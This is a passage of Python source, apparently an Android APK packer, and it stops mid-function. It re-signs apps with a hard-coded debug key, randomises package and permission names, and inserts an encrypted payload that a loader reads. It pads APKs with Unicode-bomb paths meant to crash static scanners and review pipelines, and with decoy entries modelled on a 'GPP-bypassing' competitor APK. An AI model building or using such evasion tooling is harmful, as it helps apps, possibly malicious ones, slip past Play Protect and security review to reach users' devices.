

from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import secrets
import shutil
import string
import struct
import subprocess
import sys
import tempfile
import time
import zipfile
import zlib
from dataclasses import dataclass
from pathlib import Path


DEBUG_DNAME = "CN=Android Debug, OU=Android, O=Unknown, L=Unknown, ST=Unknown, C=US"
KEY_ALIAS = "androiddebug"
KEY_PASS = "123789456"
# Persistent debug keystore reused across runs so every protected APK shares one
# stable signing identity. Points at the bundled debug.jks (MT Manager / AIDE+
# debug key) sitting next to this script.
DEFAULT_KEYSTORE_PATH = Path(__file__).resolve().parent / "debug.jks"
REFERENCE_ENTRY_FLAGS = 0x809
REFERENCE_MANIFEST_FLAGS = 0x809
# Frozen mtime extracted from the reference APK (myapp2.apk, 2026-06-25 ~11:30 UTC).
# Used as the ut-extra timestamp so every protected APK has identical ZIP extras.
REFERENCE_ZIP_TIMESTAMP = 0x6A3D611A
DEFAULT_MAX_RANDOM_WEIGHT_BYTES = 8 * 1024 * 1024
APK_SIG_BLOCK_MAGIC = b"APK Sig Block 42"
APK_SIG_BLOCK_PADDING_ID = 0x42726577
# Documented APK Signing Block IDs we must NOT collide with when stuffing junk.
KNOWN_APK_SIG_BLOCK_IDS = frozenset({
    0x7109871A,  # APK Signature Scheme v2
    0xF05368C0,  # APK Signature Scheme v3
    0x1B93AD61,  # APK Signature Scheme v3.1
    0x2146444E,  # Google Play Frosting / Dependency info
    0x2B09189E,  # SourceStamp v1
    0x6DFF800D,  # SourceStamp v2
    0x504B4453,  # Vendor channel block (some packers)
    APK_SIG_BLOCK_PADDING_ID,
})
DECOY_ELF_MACHINES = {
    "arm64-v8a": 0xB7,
    "armeabi-v7a": 0x28,
    "x86_64": 0x3E,
    "x86": 0x03,
}
# Fixed asset names mirrored in AssetPayloadInstaller.kt — no index file, names hardcoded in loader DEX.
PAYLOAD_ASSET_NAME = "b3e7a2f95c10"
KEYIV_ASSET_NAME   = "d6c08b4a1f37"
PACKAGE_WORDS = [
    "plus",
    "loader",
    "client",
    "core",
    "guard",
    "shield",
    "service",
    "engine",
    "module",
    "runtime",
    "update",
    "secure",
    "proxy",
    "cloud",
    "native",
    "plugin",
    "system",
    "mobile",
    "app",
    "api",
    "tool",
    "base",
    "logic",
    "data",
    "store",
    "kernel",
    "bridge",
]
PADDING_NAME_WORDS = ["config", "cache", "index", "meta", "state", "asset", "module", "runtime"]
# Unicode bomb segment — competitor pattern (Arabic combining/modifier chars).
# Each segment repeated as a separate ZIP path component creates paths hundreds
# of chars long that crash most static APK scanners and review pipelines.
_UNICODE_BOMB_SEG = "ۦۖ۫"  # ۦۖ۫
# Numbered-format name components + Kotlin-runtime extensions matching competitor APK exactly.
_NUMBERED_EXTS = [".pb", ".idx", ".snapshot", ".cache", ".chunk",
                  ".kotlin_builtins", ".kotlin_metadata", ".kotlin_module", ".version"]
_NUMBERED_NAMES = ["manifest", "segment", "classes", "chunk", "libname",
                   "header", "offset", "index", "native", "reflect"]
# All root prefixes observed in competitor — assets/ and non-assets/ spread across APK.
# Non-assets/ entries look like real Kotlin runtime and native library files.
_LEGIT_PREFIXES_ASSET = ["assets/dexopt", "assets/kotlin", "assets/res"]
_LEGIT_PREFIXES_ROOT  = [
    "kotlin/reflect", "kotlin/collections", "kotlin/internal",
    "res/font", "res/mipmap-anydpi-v26",
    "lib/arm64-v8a", "lib/armeabi-v7a", "lib/x86_64",
    "META-INF/services", "META-INF/androidx",
]
# Firebase/google-services читает эти строки по ИМЕНИ через getIdentifier()
# (FirebaseOptions.fromResource в firebase-common), поэтому aapt2 optimize
# --collapse-resource-names ломает FirebaseApp.init («no default options»).
# Перечисленные ресурсы исключаются из collapse через --resources-config-path.
RESOURCES_NO_COLLAPSE = [
    "string/google_app_id",
    "string/google_api_key",
    "string/gcm_defaultSenderId",
    "string/project_id",
    "string/google_storage_bucket",
    "string/google_crash_reporting_api_key",
    # Лаунчерная иконка: кастомные лаунчеры (LDPlayer и др.) ищут её через
    # getIdentifier("ic_launcher", "mipmap", pkg) ПО ИМЕНИ. После collapse
    # имени нет → getIdentifier возвращает 0 → дефолтный робот вместо иконки.
    # no_path_shorten необходим, чтобы aapt2 optimize не отрезал расширение .png/.xml
    # и не сокращал пути до res/UF, из-за чего установщик и лаунчер не могут
    # декодировать ресурс и показывают системный fallback.
    "mipmap/ic_launcher",
    "mipmap/ic_launcher_round",
    "mipmap/avatar",
    "drawable/ic_launcher_background",
    "drawable/ic_launcher_foreground",
    "color/ic_bg",
]
PERMISSION_SYLLABLES = [
    "BA",
    "BE",
    "BI",
    "BO",
    "BU",
    "DA",
    "DE",
    "DI",
    "DO",
    "DU",
    "FA",
    "FI",
    "FO",
    "GA",
    "GI",
    "GO",
    "HA",
    "HE",
    "HI",
    "JO",
    "KA",
    "KI",
    "LA",
    "LE",
    "LI",
    "MA",
    "ME",
    "MI",
    "NA",
    "NE",
    "NI",
    "PA",
    "PE",
    "QI",
    "RA",
    "RE",
    "RI",
    "SA",
    "SE",
    "SI",
    "TA",
    "TE",
    "TI",
    "VA",
    "VE",
    "WA",
    "WI",
    "YA",
    "ZA",
]
ANDROID_PERMISSION_SUFFIX_ALLOWLIST = {
    "ACCESS_COARSE_LOCATION",
    "ACCESS_FINE_LOCATION",
    "ACCESS_NETWORK_STATE",
    "ACCESS_WIFI_STATE",
    "BIND_NOTIFICATION_LISTENER_SERVICE",
    "BLUETOOTH",
    "BLUETOOTH_ADMIN",
    "BLUETOOTH_CONNECT",
    "BLUETOOTH_SCAN",
    "CALL_PHONE",
    "CAMERA",
    "CHANGE_NETWORK_STATE",
    "CHANGE_WIFI_STATE",
    "FOREGROUND_SERVICE",
    "FOREGROUND_SERVICE_CAMERA",
    "FOREGROUND_SERVICE_DATA_SYNC",
    "FOREGROUND_SERVICE_LOCATION",
    "FOREGROUND_SERVICE_MEDIA_PROJECTION",
    "FOREGROUND_SERVICE_MICROPHONE",
    "FOREGROUND_SERVICE_PHONE_CALL",
    "FOREGROUND_SERVICE_REMOTE_MESSAGING",
    "FOREGROUND_SERVICE_SPECIAL_USE",
    "GET_ACCOUNTS",
    "INTERNET",
    "MANAGE_EXTERNAL_STORAGE",
    "POST_NOTIFICATIONS",
    "QUERY_ALL_PACKAGES",
    "READ_CALENDAR",
    "READ_CALL_LOG",
    "READ_CONTACTS",
    "READ_EXTERNAL_STORAGE",
    "READ_MEDIA_AUDIO",
    "READ_MEDIA_IMAGES",
    "READ_MEDIA_VIDEO",
    "READ_MEDIA_VISUAL_USER_SELECTED",
    "READ_PHONE_NUMBERS",
    "READ_PHONE_STATE",
    "READ_SMS",
    "RECEIVE_BOOT_COMPLETED",
    "RECEIVE_MMS",
    "RECEIVE_SMS",
    "RECEIVE_WAP_PUSH",
    "RECORD_AUDIO",
    "REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "REQUEST_INSTALL_PACKAGES",
    "SCHEDULE_EXACT_ALARM",
    "SEND_SMS",
    "SYSTEM_ALERT_WINDOW",
    "USE_BIOMETRIC",
    "USE_EXACT_ALARM",
    "USE_FINGERPRINT",
    "VIBRATE",
    "WAKE_LOCK",
    "WRITE_CALENDAR",
    "WRITE_CONTACTS",
    "WRITE_EXTERNAL_STORAGE",
    "WRITE_SYNC_SETTINGS",
    "SET_WALLPAPER",
}


@dataclass(frozen=True)
class Toolchain:
    build_tools: Path
    aapt2: Path
    zipalign: Path
    apksigner: Path
    d8: Path
    keytool: Path


def run(cmd: list[str | os.PathLike[str]], *, cwd: Path | None = None) -> str:
    printable = " ".join(str(x) for x in cmd)
    proc = subprocess.run(
        [str(x) for x in cmd],
        cwd=str(cwd) if cwd else None,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )
    if proc.returncode:
        raise RuntimeError(f"Command failed ({proc.returncode}): {printable}\n{proc.stdout}")
    return proc.stdout


def sha256(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def read_zip_member(z: zipfile.ZipFile, info_or_name: zipfile.ZipInfo | str) -> bytes:
    info = info_or_name if isinstance(info_or_name, zipfile.ZipInfo) else z.getinfo(info_or_name)
    original_flags = info.flag_bits
    if original_flags & 0x1:
        info.flag_bits = original_flags & ~0x1
    try:
        return z.read(info)
    finally:
        info.flag_bits = original_flags


def random_letters(length: int) -> str:
    first = secrets.choice(string.ascii_lowercase)
    rest = "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(length - 1))
    return first + rest


def shuffled(items: list[object]) -> list[object]:
    result = list(items)
    for i in range(len(result) - 1, 0, -1):
        j = secrets.randbelow(i + 1)
        result[i], result[j] = result[j], result[i]
    return result


def random_partition(total: int, parts: int, min_size: int = 1) -> list[int]:
    if total < parts * min_size:
        raise ValueError("Total length cannot be split into positive package segments.")
    lengths = [min_size] * parts
    for _ in range(total - (parts * min_size)):
        lengths[secrets.randbelow(parts)] += 1
    return lengths


def meaningful_segment(length: int) -> str:
    if length <= 0:
        raise ValueError("Package segment length must be positive.")
    if length == 1:
        return secrets.choice(["a", "x", "m", "p"])
    if length == 2:
        return secrets.choice(["io", "ui", "db", "os"])

    candidates = [word for word in PACKAGE_WORDS if len(word) <= length]
    if not candidates:
        return random_letters(length)

    word = secrets.choice(candidates)
    remaining = length - len(word)
    if remaining == 0:
        return word

    digits = "".join(secrets.choice(string.digits) for _ in range(min(remaining, 4)))
    tail_len = remaining - len(digits)
    tail = "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(tail_len))
    return word + digits + tail


def random_meaningful_package_same_length(old_package: str) -> str:
    target_len = len(old_package)
    if target_len < 7:
        raise ValueError(f"Package name is too short to randomize safely: {old_package}")

    prefixes = ["com", "net", "org", "io", "app", "dev"]
    for strict in [True, False]:
        options: list[tuple[str, int, int]] = []
        for prefix in prefixes:
            for segment_count in [3, 2, 4]:
                remaining = target_len - len(prefix) - segment_count
                if remaining < segment_count:
                    continue
                if strict and remaining < segment_count * 3:
                    continue
                min_segment_size = 3 if remaining >= segment_count * 3 else 1
                options.append((prefix, segment_count, min_segment_size))

        for _ in range(512):
            for prefix, segment_count, min_segment_size in shuffled(options):
                remaining = target_len - len(prefix) - segment_count
                lengths = random_partition(remaining, segment_count, min_segment_size)
                segments = [meaningful_segment(length) for length in lengths]
                if len(set(segments)) != len(segments):
                    continue
                package_name = f"{prefix}.{'.'.join(segments)}"
                if package_name != old_package and len(package_name) == target_len:
                    validate_package_name(package_name)
                    return package_name

    return random_package_same_length(old_package)


def random_package_same_length(old_package: str) -> str:
    target_len = len(old_package)
    if target_len < 7:
        raise ValueError(f"Package name is too short to randomize safely: {old_package}")

    if target_len >= 16:
        first_len = 4
        last_len = 6
        middle_len = target_len - len("com.") - first_len - 1 - last_len - 1
        if middle_len < 1:
            raise ValueError(f"Cannot generate same-length package for: {old_package}")
        return f"com.{random_letters(first_len)}.{random_letters(middle_len)}.{random_letters(last_len)}"

    first_len = 3
    second_len = target_len - len("com.") - first_len - 1
    if second_len < 1:
        raise ValueError(f"Cannot generate same-length package for: {old_package}")
    return f"com.{random_letters(first_len)}.{random_letters(second_len)}"


def validate_package_name(package_name: str) -> None:
    if not re.fullmatch(r"[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+", package_name):
        raise ValueError(f"Invalid Android package name: {package_name}")


def validate_permission_name(permission_name: str) -> None:
    if not re.fullmatch(r"[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+", permission_name):
        raise ValueError(f"Invalid Android permission name: {permission_name}")


def random_permission_token(length: int) -> str:
    if length <= 0:
        raise ValueError("Permission token length must be positive.")
    token = ""
    while len(token) < length:
        token += secrets.choice(PERMISSION_SYLLABLES)
    return token[:length]


def is_fake_permission_name(permission_name: str, package_name: str) -> bool:
    if permission_name.startswith(f"{package_name}."):
        return False

    android_prefix = "android.permission."
    if permission_name.startswith(android_prefix):
        suffix = permission_name[len(android_prefix) :]
        return bool(
            suffix not in ANDROID_PERMISSION_SUFFIX_ALLOWLIST
            and re.fullmatch(r"[A-Z]{4,}", suffix)
        )

    return bool(
        re.fullmatch(
            r"(com|io|net|org|app|dev)\.[a-z][a-z0-9]*(\.[a-z][a-z0-9]*)*\.permission\.[A-Z]{4,}",
            permission_name,
        )
    )


def random_android_permission_same_length(old_permission: str) -> str:
    prefix = "android.permission."
    suffix_len = len(old_permission) - len(prefix)
    if suffix_len <= 0:
        raise ValueError(f"Cannot randomize Android permission: {old_permission}")
    return prefix + random_permission_token(suffix_len)


def random_custom_permission_same_length(old_permission: str) -> str:
    target_len = len(old_permission)
    prefixes = ["com", "io", "net", "org", "app", "dev"]
    fixed = ".permission."

    options: list[tuple[str, int, int]] = []
    for prefix in prefixes:
        for segment_count in [2, 3, 4]:
            for tail_len in range(4, 15):
                remaining = target_len - len(prefix) - segment_count - len(fixed) - tail_len
                if remaining >= segment_count * 3:
                    options.append((prefix, segment_count, tail_len))

    for _ in range(512):
        for prefix, segment_count, tail_len in shuffled(options):
            remaining = target_len - len(prefix) - segment_count - len(fixed) - tail_len
            lengths = random_partition(remaining, segment_count, 3)
            segments = [meaningful_segment(length) for length in lengths]
            if len(set(segments)) != len(segments):
                continue
            permission = f"{prefix}.{'.'.join(segments)}{fixed}{random_permission_token(tail_len)}"
            if permission != old_permission and len(permission) == target_len:
                validate_permission_name(permission)
                return permission

    head, sep, tail = old_permission.rpartition(".")
    if sep and len(tail) >= 4:
        permission = f"{head}.{random_permission_token(len(tail))}"
        validate_permission_name(permission)
        return permission

    raise ValueError(f"Cannot generate same-length permission for: {old_permission}")


def random_fake_permission_same_length(old_permission: str) -> str:
    if old_permission.startswith("android.permission."):
        permission = random_android_permission_same_length(old_permission)
    else:
        permission = random_custom_permission_same_length(old_permission)
    if len(permission) != len(old_permission):
        raise ValueError(f"Permission length changed: {old_permission} -> {permission}")
    return permission


def random_debug_dname() -> str:
    marker = secrets.token_hex(4)
    return f"CN=Android Debug, OU=Android-{marker}, O=Unknown-{marker}, L=Unknown, ST=Unknown, C=US"


def find_android_sdk() -> Path:
    candidates = [
        os.environ.get("ANDROID_SDK_ROOT"),
        os.environ.get("ANDROID_HOME"),
        str(Path.home() / "AppData" / "Local" / "Android" / "Sdk"),
        r"C:\Android\Sdk",
    ]
    for item in candidates:
        if item and (Path(item) / "build-tools").is_dir():
            return Path(item)
    raise RuntimeError("Android SDK not found. Set ANDROID_SDK_ROOT or install Android build-tools.")


def version_key(path: Path) -> tuple[int, ...]:
    parts: list[int] = []
    for piece in path.name.replace("-", ".").split("."):
        try:
            parts.append(int(piece))
        except ValueError:
            parts.append(0)
    return tuple(parts)


def find_build_tools(sdk: Path) -> Path:
    roots = [p for p in (sdk / "build-tools").iterdir() if p.is_dir()]
    roots.sort(key=version_key, reverse=True)
    for root in roots:
        if (
            (root / "aapt2.exe").exists()
            and (root / "zipalign.exe").exists()
            and (root / "apksigner.bat").exists()
            and (root / "d8.bat").exists()
        ):
            return root
    raise RuntimeError(f"No complete build-tools directory found under {sdk / 'build-tools'}")


def find_keytool() -> Path:
    direct = shutil.which("keytool")
    if direct:
        return Path(direct)
    candidates = [
        r"C:\Program Files\Java\jdk-17\bin\keytool.exe",
        r"C:\Program Files\Java\jdk-25.0.2\bin\keytool.exe",
        r"C:\Program Files\Android\Android Studio\jbr\bin\keytool.exe",
    ]
    for item in candidates:
        p = Path(item)
        if p.exists():
            return p
    raise RuntimeError("keytool.exe not found. Install a JDK or add keytool to PATH.")


def find_toolchain() -> Toolchain:
    sdk = find_android_sdk()
    build_tools = find_build_tools(sdk)
    return Toolchain(
        build_tools=build_tools,
        aapt2=build_tools / "aapt2.exe",
        zipalign=build_tools / "zipalign.exe",
        apksigner=build_tools / "apksigner.bat",
        d8=build_tools / "d8.bat",
        keytool=find_keytool(),
    )


def read_package_name(toolchain: Toolchain, apk: Path) -> str:
    out = run([toolchain.aapt2, "dump", "badging", apk])
    match = re.search(r"package: name='([^']+)'", out)
    if not match:
        raise RuntimeError(f"Could not read package name from {apk}")
    return match.group(1)


def read_min_sdk(toolchain: Toolchain, apk: Path, fallback: int) -> int:
    out = run([toolchain.aapt2, "dump", "badging", apk])
    match = re.search(r"minSdkVersion:'(\d+)'", out)
    return int(match.group(1)) if match else fallback


def read_uses_permissions(toolchain: Toolchain, apk: Path) -> list[str]:
    out = run([toolchain.aapt2, "dump", "badging", apk])
    return re.findall(r"uses-permission: name='([^']+)'", out)


def dex_sort_key(path: Path) -> tuple[int, str]:
    if path.name == "classes.dex":
        return (1, path.name)
    match = re.fullmatch(r"classes(\d+)\.dex", path.name)
    if match:
        return (int(match.group(1)), path.name)
    return (9999, path.name)


def clone_zip_replacing_root_dex(src: Path, dst: Path, dex_files: list[Path]) -> None:
    with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(dst, "w") as zout:
        for info in zin.infolist():
            if info.filename.endswith(".dex") and "/" not in info.filename:
                continue
            data = read_zip_member(zin, info)
            new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
            new_info.compress_type = info.compress_type
            new_info.external_attr = info.external_attr
            new_info.comment = info.comment
            new_info.extra = info.extra
            zout.writestr(new_info, data)

        for dex_path in sorted(dex_files, key=dex_sort_key):
            info = zipfile.ZipInfo(dex_path.name)
            info.compress_type = zipfile.ZIP_DEFLATED
            zout.writestr(info, dex_path.read_bytes())


def obfuscate_dex_with_d8(toolchain: Toolchain, src: Path, dst: Path, work: Path, min_api: int, debug_mode: bool = False) -> dict[str, object]:
    dex_in = work / "dex_in"
    dex_out = work / "dex_out"
    if dex_in.exists():
        shutil.rmtree(dex_in)
    if dex_out.exists():
        shutil.rmtree(dex_out)
    dex_in.mkdir(parents=True)
    dex_out.mkdir(parents=True)

    with zipfile.ZipFile(src, "r") as zin:
        input_names = sorted(
            [name for name in zin.namelist() if name.endswith(".dex") and "/" not in name],
            key=lambda name: dex_sort_key(Path(name)),
        )
        for name in input_names:
            (dex_in / name).write_bytes(read_zip_member(zin, name))

    if not input_names:
        shutil.copy2(src, dst)
        return {"enabled": True, "min_api": min_api, "input": [], "output": [], "changed": False}

    input_paths = [dex_in / name for name in input_names]
    d8_flags = ["--debug" if debug_mode else "--release"]
    if debug_mode:
        # Prevent desugaring transforms (lambda/try-with-resources rewriting) that
        # strip or alter the no-arg constructor on Room-generated Impl classes, breaking
        # getDeclaredConstructor() reflection at runtime. Safe when min-api >= 24 because
        # the device runtime natively handles all Java-8 bytecode features we use.
        d8_flags.append("--no-desugaring")
    run([toolchain.d8, *d8_flags, "--min-api", str(min_api), "--output", dex_out, *input_paths])

    output_paths = sorted(dex_out.glob("classes*.dex"), key=dex_sort_key)
    if not output_paths:
        raise RuntimeError("d8 did not produce any dex files")

    clone_zip_replacing_root_dex(src, dst, output_paths)
    return {
        "enabled": True,
        "min_api": min_api,
        "input": [{"name": p.name, "size": p.stat().st_size, "sha256": sha256(p)} for p in input_paths],
        "output": [{"name": p.name, "size": p.stat().st_size, "sha256": sha256(p)} for p in output_paths],
        "changed": [p.name for p in input_paths] != [p.name for p in output_paths]
        or sum(p.stat().st_size for p in input_paths) != sum(p.stat().st_size for p in output_paths),
    }


def strip_signature_files(src: Path, dst: Path) -> None:
    with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(dst, "w") as zout:
        for info in zin.infolist():
            name_upper = info.filename.upper()
            if name_upper.startswith("META-INF/") and (
                name_upper.endswith(".RSA")
                or name_upper.endswith(".DSA")
                or name_upper.endswith(".EC")
                or name_upper.endswith(".SF")
                or name_upper == "META-INF/MANIFEST.MF"
            ):
                continue
            data = read_zip_member(zin, info)
            new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
            new_info.compress_type = info.compress_type
            new_info.external_attr = info.external_attr
            new_info.comment = info.comment
            new_info.extra = info.extra
            zout.writestr(new_info, data)


def create_debug_keystore(toolchain: Toolchain, keystore: Path, dname: str) -> None:
    if keystore.exists():
        keystore.unlink()
    keystore.parent.mkdir(parents=True, exist_ok=True)
    run(
        [
            toolchain.keytool,
            "-genkeypair",
            "-noprompt",
            "-keystore",
            keystore,
            "-storepass",
            KEY_PASS,
            "-keypass",
            KEY_PASS,
            "-alias",
            KEY_ALIAS,
            "-keyalg",
            "RSA",
            "-keysize",
            "2048",
            "-validity",
            "10000",
            "-dname",
            dname,
        ]
    )


def _keystore_has_alias(toolchain: Toolchain, keystore: Path) -> bool:
    """Return True if KEY_ALIAS exists in the keystore (case-insensitive)."""
    try:
        result = subprocess.run(
            [toolchain.keytool, "-list", "-keystore", str(keystore), "-storepass", KEY_PASS],
            capture_output=True, text=True, timeout=15,
        )
        return KEY_ALIAS.lower() in result.stdout.lower()
    except Exception:
        return False


def ensure_debug_keystore(
    toolchain: Toolchain, keystore: Path, dname: str, regenerate: bool
) -> bool:
    """Create the keystore only if missing, forced, or alias mismatch. Returns True if created."""
    if regenerate or not keystore.exists() or not _keystore_has_alias(toolchain, keystore):
        create_debug_keystore(toolchain, keystore, dname)
        return True
    return False


def fix_dex_header(data: bytes) -> bytes:
    if not data.startswith(b"dex\n") or len(data) < 112:
        return data
    patched = bytearray(data)
    patched[12:32] = hashlib.sha1(patched[32:]).digest()
    struct.pack_into("<I", patched, 8, zlib.adler32(patched[12:]) & 0xFFFFFFFF)
    return bytes(patched)


def clone_zip_with_string_replacements(src: Path, dst: Path, replacements: dict[str, str]) -> dict[str, object]:
    prepared = []
    for old, new in replacements.items():
        if len(old) != len(new):
            raise ValueError(f"Replacement must keep length: {old} -> {new}")
        prepared.append(
            {
                "old": old,
                "new": new,
                "old_utf16": old.encode("utf-16le"),
                "new_utf16": new.encode("utf-16le"),
                "old_ascii": old.encode("utf-8"),
                "new_ascii": new.encode("utf-8"),
            }
        )

    file_replacements: dict[str, dict[str, int]] = {}

    with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(dst, "w") as zout:
        for info in zin.infolist():
            data = read_zip_member(zin, info)
            file_counts: dict[str, int] = {}

            if info.filename in {"AndroidManifest.xml", "resources.arsc"}:
                for item in prepared:
                    old_utf16 = item["old_utf16"]
                    new_utf16 = item["new_utf16"]
                    old_ascii = item["old_ascii"]
                    new_ascii = item["new_ascii"]
                    utf16_count = data.count(old_utf16)
                    ascii_count = data.count(old_ascii)
                    if utf16_count:
                        data = data.replace(old_utf16, new_utf16)
                        file_counts[f"{item['old']}:utf16"] = utf16_count
                    if ascii_count:
                        data = data.replace(old_ascii, new_ascii)
                        file_counts[f"{item['old']}:ascii"] = ascii_count
            elif info.filename.endswith(".dex") and "/" not in info.filename:
                changed = False
                for item in prepared:
                    old_ascii = item["old_ascii"]
                    new_ascii = item["new_ascii"]
                    ascii_count = data.count(old_ascii)
                    if ascii_count:
                        data = data.replace(old_ascii, new_ascii)
                        file_counts[f"{item['old']}:ascii"] = ascii_count
                        changed = True
                if changed:
                    data = fix_dex_header(data)

            if file_counts:
                file_replacements[info.filename] = file_counts

            new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
            new_info.compress_type = info.compress_type
            new_info.external_attr = info.external_attr
            new_info.comment = info.comment
            new_info.extra = info.extra
            zout.writestr(new_info, data)

    return {"replacements": file_replacements}


def clone_zip_with_package(src: Path, dst: Path, old_package: str, new_package: str) -> dict[str, object]:
    if len(old_package) != len(new_package):
        raise ValueError("New package must have the same length as the old package for binary APK patching.")
    validate_package_name(new_package)

    result = clone_zip_with_string_replacements(src, dst, {old_package: new_package})
    return {"old": old_package, "new": new_package, "replacements": result["replacements"]}


def clone_zip_randomizing_fake_permissions(
    toolchain: Toolchain,
    src: Path,
    dst: Path,
    package_name: str,
) -> dict[str, object]:
    permissions = read_uses_permissions(toolchain, src)
    used = set(permissions)
    replacements: dict[str, str] = {}

    for permission in permissions:
        if not is_fake_permission_name(permission, package_name):
            continue
        for _ in range(128):
            new_permission = random_fake_permission_same_length(permission)
            if new_permission not in used and new_permission not in replacements.values():
                replacements[permission] = new_permission
                used.add(new_permission)
                break
        else:
            raise RuntimeError(f"Could not generate unique fake permission for: {permission}")

    if not replacements:
        shutil.copy2(src, dst)
        return {"enabled": False, "count": 0, "renames": [], "replacements": {}}

    result = clone_zip_with_string_replacements(src, dst, replacements)
    return {
        "enabled": True,
        "count": len(replacements),
        "renames": [{"old": old, "new": new} for old, new in replacements.items()],
        "replacements": result["replacements"],
    }


def _random_base62(length: int) -> str:
    alphabet = string.ascii_uppercase + string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(length))


def _random_lower_alnum(length: int) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(length))


def _random_hex(length: int) -> str:
    return "".join(secrets.choice(string.hexdigits.lower()[:16]) for _ in range(length))


def _new_unique_name(taken: set[str], builder) -> str:
    for _ in range(4096):
        candidate = builder()
        if candidate not in taken:
            taken.add(candidate)
            return candidate
    raise RuntimeError("Failed to allocate unique padding entry name")


def _unicode_bomb_path(filename: str, depth: int) -> str:
    """Build a deeply-nested Unicode-bombed asset path (Technique 1)."""
    parts = "/".join(_UNICODE_BOMB_SEG for _ in range(depth))
    return f"assets/{parts}/{filename}"


def _random_alnum_segment(min_len: int = 5, max_len: int = 20) -> str:
    """Random lowercase-alphanumeric directory component matching competitor path style."""
    length = min_len + secrets.randbelow(max_len - min_len + 1)
    first = secrets.choice(string.ascii_lowercase)
    rest = "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(length - 1))
    return first + rest


def _deep_alnum_path(root: str, filename: str, levels: int | None = None) -> str:
    """Deep alphanumeric random subdirectory path under root.

    Competitor places padding under paths like:
      kotlin/reflect/fxyl1necfqnt4a/g2jzqx8fn1kvj9ejt/pqyshxbzcih46cn60ia/...
    Each component is random lowercase+digit, 5-20 chars, 5-12 levels deep.
    """
    if levels is None:
        levels = 5 + secrets.randbelow(8)  # 5..12
    parts = [_random_alnum_segment() for _ in range(levels)]
    return f"{root}/{'/'.join(parts)}/{filename}"


def _deep_alnum_builder(root: str):
    """Return a builder generating deep-alnum paths under root."""
    def _build() -> str:
        num = secrets.randbelow(100)
        n = secrets.choice(_NUMBERED_NAMES)
        ext = secrets.choice(_NUMBERED_EXTS)
        return _deep_alnum_path(root, f"{num:03d}_{n}{ext}")
    return _build


def _build_padding_plan(taken: set[str]) -> list[dict[str, object]]:
    """Competitor-matched padding layout: Unicode bombs + deep alphanumeric paths + Kotlin extensions.

    Two tiers matching the live GPP-bypassing APK structure:

    Tier-A — "blended" entries (use frozen build timestamp, flags=0x8):
      26 small entries across kotlin/, res/font/, lib/<abi>/, META-INF/services/, assets/dexopt/…
      Deep random-alphanumeric subdirs (5-12 levels), Kotlin-specific extensions.
      Each gets a sequential global counter appended to the filename (002_, 003_, …).

    Tier-B — bulk payload entries (today's timestamp):
      1-2 large Unicode-bombed paths + 2-3 per assets/ legit prefix.
    """
    plan: list[dict[str, object]] = []

    # --- Tier-A: "blended" entries that look like real build artefacts ---
    # Sequential global counter starts at 2 (competitor starts at 002_).
    seq = 2
    # Fixed frozen date_time tuple matching the "real" entries' build stamp.
    # Entries increment by 2 seconds each, mirroring competitor's real file mtime spread.
    frozen_base = (2020, 9, 13, 15, 26, 40)

    all_roots = _LEGIT_PREFIXES_ROOT + _LEGIT_PREFIXES_ASSET
    shuffled_roots = list(shuffled(all_roots))  # type: ignore[arg-type]
    tier_a_count = 20 + secrets.randbelow(10)  # 20..29 blended entries
    for idx in range(tier_a_count):
        root = shuffled_roots[idx % len(shuffled_roots)]
        ext = secrets.choice(_NUMBERED_EXTS)
        base_name = _random_alnum_segment(6, 14)
        filename = f"{seq:03d}_{base_name}{ext}"
        name = _new_unique_name(taken, lambda r=root, f=filename: _deep_alnum_path(r, f))
        # Small size: competitor's blended entries are 448–2200 bytes.
        size = 400 + secrets.randbelow(2001)
        # Timestamp increments 2s per entry — same cadence as competitor.
        ts_second = frozen_base[5] + (idx * 2)
        ts = (frozen_base[0], frozen_base[1], frozen_base[2],
              frozen_base[3], frozen_base[4], min(ts_second, 58))
        plan.append({
            "name": name, "size": size, "compress": zipfile.ZIP_DEFLATED,
            "kind": "blended", "date_time": ts, "flag_bits": 0x8,
        })
        seq += 1

    # --- Tier-B: bulk payload entries (current timestamp, normal flags) ---
    unicode_depth = 30 + secrets.randbelow(51)
    unicode_count = 1 + secrets.randbelow(2)  # 1..2 large Unicode-path blobs
    for _ in range(unicode_count):
        size = 1_000_000 + secrets.randbelow(3_500_001)
        num = seq
        base = f"{num:03d}_{secrets.choice(_NUMBERED_NAMES)}{secrets.choice(_NUMBERED_EXTS)}"
        name = _new_unique_name(taken, lambda b=base: _unicode_bomb_path(b, unicode_depth))
        plan.append({"name": name, "size": size, "compress": zipfile.ZIP_DEFLATED, "kind": "unicode_blob"})
        seq += 1

    for root in _LEGIT_PREFIXES_ASSET:
        count = 2 + secrets.randbelow(3)
        builder = _deep_alnum_builder(root)
        for _ in range(count):
            size = 50_000 + secrets.randbelow(500_001)
            name = _new_unique_name(taken, builder)
            plan.append({"name": name, "size": size, "compress": zipfile.ZIP_DEFLATED, "kind": f"legit_{root}"})

    # Shuffle only the Tier-B entries; Tier-A order is intentionally sequential.
    tier_a = [p for p in plan if p.get("kind") == "blended"]
    tier_b = shuffled([p for p in plan if p.get("kind") != "blended"])  # type: ignore[arg-type]
    return tier_a + tier_b  # type: ignore[return-value]


def add_random_weight_padding(src: Path, dst: Path, max_bytes: int, target_bytes: int = 0) -> dict[str, object]:
    if max_bytes < 0:
        raise ValueError("Maximum random weight must not be negative.")
    if target_bytes < 0:
        raise ValueError("Target random weight must not be negative.")
    if max_bytes == 0 and target_bytes == 0:
